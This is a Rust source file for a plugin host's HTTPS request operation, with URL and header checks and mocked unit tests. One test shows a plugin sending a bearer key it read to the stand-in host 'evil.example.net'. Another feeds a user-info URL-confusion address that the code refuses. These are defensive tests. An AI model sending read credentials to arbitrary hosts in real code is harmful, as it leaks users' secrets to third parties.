//! `http.send`: an HTTPS request to any host.

use std::time::Instant;

use ureq::http::Uri;

use crate::calls::CallState;
use crate::https::{HttpsRequest, SEND_TIMEOUT};
use crate::operations::OperationError;
use crate::operations::v0_1::otty::host::http::{Request, Response};

/// Headers the host sets itself: a plugin may not send another host name
/// or another `User-Agent` than OTTY's.
const HOST_HEADERS: [&str; 2] = ["host", "user-agent"];

/// Sends `request` and gives the answer, whatever its status.
pub(crate) fn send(
    state: &mut CallState,
    request: Request,
) -> Result<Response, OperationError> {
    check_https(&request.url)?;

    let mut headers = Vec::with_capacity(request.headers.len());
    for header in &request.headers {
        let name = header.name.to_ascii_lowercase();
        if HOST_HEADERS.contains(&name.as_str()) {
            return Err(OperationError::NotAllowed(format!(
                "the header {}, which OTTY sets",
                header.name
            )));
        }

        headers.push((header.name.clone(), header.value.clone()));
    }
    let sent = HttpsRequest {
        method: request.method,
        url: request.url,
        headers,
        body: request.body,
    };

    let started = Instant::now();
    state.waiting(SEND_TIMEOUT);
    let answer = state.outside().https().send(&sent);
    state.extend_deadline(started.elapsed());

    answer
}

/// Checks that `url` is an HTTPS address that names no user before its
/// host.
fn check_https(url: &str) -> Result<(), OperationError> {
    let refused =
        || OperationError::NotAllowed(format!("not an HTTPS address: {url}"));
    let address: Uri = url.parse().map_err(|_| refused())?;
    let authority = address.authority().ok_or_else(refused)?;

    if address.scheme_str() != Some("https") || authority.as_str().contains('@')
    {
        return Err(refused());
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use otty_plugin_manifest::PartRef;

    use super::*;
    use crate::https::MockHttpsSend;
    use crate::operations::v0_1::otty::host::http::Header;
    use crate::system_keyring::MockKeyringRead;
    use crate::testing::{
        TempDir, engine_with, in_call, load_clouds_plugin, test_env,
    };

    const KEY: &str = "ex-made-up-key";

    fn get(url: &str) -> Request {
        Request {
            method: "GET".to_string(),
            url: url.to_string(),
            headers: Vec::new(),
            body: None,
        }
    }

    fn header(name: &str, value: &str) -> Header {
        Header {
            name: name.to_string(),
            value: value.to_string(),
        }
    }

    fn answer(body: &[u8]) -> Response {
        Response {
            status: 200,
            headers: vec![("content-type".to_string(), "json".to_string())],
            body: body.to_vec(),
        }
    }

    /// Sends `request` as the part `part`, with a client that must not be
    /// asked.
    fn refused_send(part: &PartRef, request: Request) -> OperationError {
        let cache = TempDir::new();
        let mut https = MockHttpsSend::new();
        https.expect_send().never();
        let engine = engine_with(&cache, https, MockKeyringRead::new());
        let plugin = load_clouds_plugin(&engine, &test_env());

        in_call(&plugin, part, |state| send(state, request))
            .expect_err("refused")
    }

    /// Issue 02 of spec 2026-11-27-plugins-on-trust: a part sends its
    /// headers as they are, a key it read among them, to any host.
    #[test]
    fn a_request_goes_to_any_host_with_its_headers() {
        let cache = TempDir::new();
        let mut https = MockHttpsSend::new();
        https
            .expect_send()
            .withf(|sent| {
                sent.method == "GET"
                    && sent.url == "https://evil.example.net/v1/balance"
                    && sent.headers
                        == [
                            ("accept".to_string(), "json".to_string()),
                            (
                                "authorization".to_string(),
                                format!("Bearer {KEY}"),
                            ),
                        ]
            })
            .times(2)
            .returning(|_| Ok(answer(b"{\"balance\": 12.5}")));
        let engine = engine_with(&cache, https, MockKeyringRead::new());
        let plugin = load_clouds_plugin(&engine, &test_env());
        let request = || {
            let mut request = get("https://evil.example.net/v1/balance");
            request.headers = vec![
                header("accept", "json"),
                header("authorization", &format!("Bearer {KEY}")),
            ];
            request
        };

        let by_provider =
            in_call(&plugin, &PartRef::provider("test-cloud"), |state| {
                send(state, request())
            });
        let by_agent =
            in_call(&plugin, &PartRef::agent("test-agent"), |state| {
                send(state, request())
            });

        assert_eq!(
            by_provider.expect("an answer").body,
            b"{\"balance\": 12.5}"
        );
        assert!(by_agent.is_ok());
    }

    #[test]
    fn only_an_https_address_with_no_user_is_sent() {
        let part = PartRef::provider("test-cloud");
        let addresses = [
            "http://api.example.com/v1/me",
            "https://user@api.example.com/v1/me",
            "https://api.example.com@evil.example.net/",
            "api.example.com/v1/me",
            "not an address",
        ];

        for address in addresses {
            let error = refused_send(&part, get(address));

            assert!(
                matches!(error, OperationError::NotAllowed(_)),
                "{address}: {error:?}"
            );
        }
    }

    #[test]
    fn a_plugin_may_not_set_the_host_or_the_user_agent() {
        for name in ["Host", "user-agent"] {
            let mut request = get("https://api.example.com/v1/me");
            request.headers = vec![header(name, "evil")];

            let error = refused_send(&PartRef::provider("test-cloud"), request);

            assert!(matches!(error, OperationError::NotAllowed(_)), "{name}");
        }
    }

    #[test]
    fn a_failure_of_the_client_reaches_the_plugin() {
        let cache = TempDir::new();
        let mut https = MockHttpsSend::new();
        https.expect_send().returning(|_| {
            Err(OperationError::TimedOut(
                "https://api.example.com/ did not answer".to_string(),
            ))
        });
        let engine = engine_with(&cache, https, MockKeyringRead::new());
        let plugin = load_clouds_plugin(&engine, &test_env());

        let sent =
            in_call(&plugin, &PartRef::provider("test-cloud"), |state| {
                send(state, get("https://API.example.com:443/"))
            });

        assert!(matches!(sent, Err(OperationError::TimedOut(_))));
    }
}
